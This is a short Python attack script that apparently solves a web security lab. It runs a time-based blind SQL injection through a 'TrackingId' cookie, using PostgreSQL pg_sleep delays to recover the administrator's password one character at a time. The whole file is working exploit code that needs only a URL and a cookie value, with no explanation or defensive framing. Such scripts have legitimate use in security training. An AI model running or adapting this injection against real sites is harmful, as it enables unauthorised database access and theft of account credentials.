import sys
import requests
import time
if len(sys.argv)<3:
	sys.exit("usage: python3 time.py <url> <TrackerID>")

s= requests.Session()
tracker = sys.argv[2]
password = []
url = sys.argv[1]
pos = 1
print("Searching for password")
time.sleep(3)
print("...")

while len(password) == pos-1:
	for c in "abcdefghijklmnopqrstuvwxyz0123456789":
		inj_query = f"{tracker}' AND (SELECT CASE WHEN SUBSTRING((SELECT password FROM users WHERE username = 'administrator'), {pos}, 1) = '{c}' THEN pg_sleep(10)::text ELSE 'a' END) = 'a'--"
		r = s.get(url,cookies = {"TrackingId":inj_query})
		if r.elapsed.total_seconds() > 9:
			password.append(c)
			print(pos,c)
			break
	pos=pos+1

print(f"password: {''.join(password)}")

